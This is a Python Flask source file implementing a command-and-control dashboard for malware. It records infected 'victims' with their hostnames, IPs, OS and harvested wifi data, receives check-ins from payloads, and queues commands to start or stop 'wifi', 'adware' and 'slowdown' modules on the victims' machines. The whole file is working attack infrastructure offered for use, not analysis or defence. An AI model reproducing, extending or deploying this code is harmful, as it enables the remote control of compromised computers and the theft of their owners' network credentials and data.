# dashboard/app.py
from flask import Flask, render_template, request, jsonify
import sqlite3
import os
import json
import datetime
from pathlib import Path

app = Flask(__name__)

# Database setup
DB_PATH = Path(__file__).parent / "database.db"

def get_db():
    conn = sqlite3.connect(DB_PATH, timeout=30)
    conn.execute("PRAGMA journal_mode=WAL")  # Better concurrency
    return conn

def init_db():
    if not DB_PATH.exists():
        conn = get_db()
        c = conn.cursor()
        c.execute('''
            CREATE TABLE IF NOT EXISTS victims (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                victim_id TEXT UNIQUE,
                hostname TEXT,
                ip TEXT,
                os TEXT,
                last_seen TEXT,
                wifi_data TEXT,
                status TEXT DEFAULT 'active'
            )
        ''')
        c.execute('''
            CREATE TABLE IF NOT EXISTS commands (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                victim_id TEXT,
                module TEXT,
                action TEXT,          -- start / stop
                timestamp TEXT
            )
        ''')
        c.execute('''
            CREATE TABLE IF NOT EXISTS checkins (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                victim_id TEXT,
                data TEXT,
                timestamp TEXT
            )
        ''')
        conn.commit()
        conn.close()
    else:
        # Patch existing database if table is missing
        conn = get_db()
        c = conn.cursor()
        c.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='checkins'")
        if not c.fetchone():
            c.execute('''
                CREATE TABLE IF NOT EXISTS checkins (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    victim_id TEXT,
                    data TEXT,
                    timestamp TEXT
                )
            ''')
            conn.commit()
        conn.close()

init_db()

@app.route('/')
def index():
    conn = get_db()
    c = conn.cursor()
    
    # Get all victims
    c.execute("SELECT * FROM victims ORDER BY last_seen DESC")
    victims = c.fetchall()
    
    # Get pending commands
    c.execute("SELECT * FROM commands ORDER BY timestamp DESC LIMIT 20")
    commands = c.fetchall()
    
    conn.close()
    
    return render_template('index.html', victims=victims, commands=commands)

# Payloads call this to check in / send data
@app.route('/checkin', methods=['POST'])
def checkin():
    data = request.json
    victim_id = data.get('victim_id') or data.get('hostname', 'unknown')
    print(f"[C2] Incoming checkin from {victim_id} - IP: {request.remote_addr}")
    wifi = data.get('wifi', [])
    
    conn = get_db()
    c = conn.cursor()
    
    now = datetime.datetime.now().isoformat()
    try:
        c.execute('''
            INSERT OR REPLACE INTO victims 
            (victim_id, hostname, ip, os, last_seen, wifi_data, status)
            VALUES (?, ?, ?, ?, ?, ?, 'active')
        ''', (
            victim_id,
            data.get('hostname'),
            data.get('ip'),
            data.get('os'),
            now,
            json.dumps(wifi)
        ))

        # store raw checkin payload for live feed
        c.execute('''
            INSERT INTO checkins (victim_id, data, timestamp)
            VALUES (?, ?, ?)
        ''', (
            victim_id,
            json.dumps(data),
            now
        ))
        
        conn.commit()
    finally:
        conn.close()
    
    return jsonify({"status": "ok", "message": "checked in"})

# Activate / deactivate a module on a victim
@app.route('/command', methods=['POST'])
def command():
    victim_id = request.form.get('victim_id')
    module = request.form.get('module')  # wifi, adware, slowdown, all
    action = request.form.get('action')  # start / stop

    if not all([victim_id, module, action]):
        return jsonify({"error": "missing params"}), 400

    conn = get_db()
    c = conn.cursor()
    now = datetime.datetime.now().isoformat()
    
    try:
        c.execute('''
            INSERT INTO commands (victim_id, module, action, timestamp)
            VALUES (?, ?, ?, ?)
        ''', (victim_id, module, action, now))
        
        conn.commit()
    finally:
        conn.close()
    
    return jsonify({"status": "command queued"})

@app.route('/api/commands/<victim_id>', methods=['GET'])
def get_commands(victim_id):
    victim_id_lower = victim_id.lower()
    print(f"[C2] Victim {victim_id} (IP: {request.remote_addr}) is polling for commands...")
    conn = get_db()
    c = conn.cursor()
    
    try:
        # Auto-register/Update victim on any contact to handle database resets
        now = datetime.datetime.now().isoformat()
        c.execute('''
            INSERT INTO victims (victim_id, hostname, ip, last_seen, status)
            VALUES (?, ?, ?, ?, 'active')
            ON CONFLICT(victim_id) DO UPDATE SET
                last_seen = excluded.last_seen,
                ip = excluded.ip,
                status = 'active'
        ''', (victim_id_lower, victim_id, request.remote_addr, now))
        conn.commit()

        # 1. Check for specific commands for this victim (case-insensitive)
        # 2. Check for global commands ('all')
        c.execute('''
            SELECT id, module, action FROM commands 
            WHERE lower(victim_id) = ? OR victim_id = 'all'
            ORDER BY timestamp DESC LIMIT 1
        ''', (victim_id_lower,))
        command = c.fetchone()
        
        if command:
            cmd_id, module, action = command
            print(f"[C2] Sending command to {victim_id}: {module} {action}")
            # Delete the command after it's been fetched so it doesn't repeat
            c.execute("DELETE FROM commands WHERE id = ?", (cmd_id,))
            conn.commit()
            return jsonify({"module": module, "action": action})
        else:
            print(f"[C2] No pending commands for {victim_id}")
    finally:
        conn.close()
    
    return jsonify({"module": None, "action": None})

@app.route('/api/checkins', methods=['GET'])
def api_checkins():
    conn = get_db()
    c = conn.cursor()

    try:
        c.execute('''
            SELECT id, victim_id, data, timestamp
            FROM checkins
            ORDER BY timestamp DESC
            LIMIT 50
        ''')

        rows = c.fetchall()
    finally:
        conn.close()

    checkins = [
        {
            "id": r[0],
            "victim_id": r[1],
            "data": json.loads(r[2]) if r[2] else {},
            "timestamp": r[3]
        }
        for r in rows
    ]

    return jsonify({"checkins": checkins})

@app.route('/api/victims', methods=['GET'])
def api_victims():
    conn = get_db()
    c = conn.cursor()
    try:
        c.execute("SELECT * FROM victims ORDER BY last_seen DESC")
        rows = c.fetchall()
    finally:
        conn.close()
    
    victims = []
    for r in rows:
        victims.append({
            "id": r[0],
            "victim_id": r[1],
            "hostname": r[2],
            "ip": r[3],
            "os": r[4],
            "last_seen": r[5],
            "wifi_data": json.loads(r[6]) if r[6] else [],
            "status": r[7]
        })
    return jsonify({"victims": victims})

if __name__ == '__main__':
    # Use environment variables or default to localhost
    host = os.environ.get('HOST', '0.0.0.0')
    port = int(os.environ.get('PORT', 5000))
    app.run(host=host, port=port, debug=True)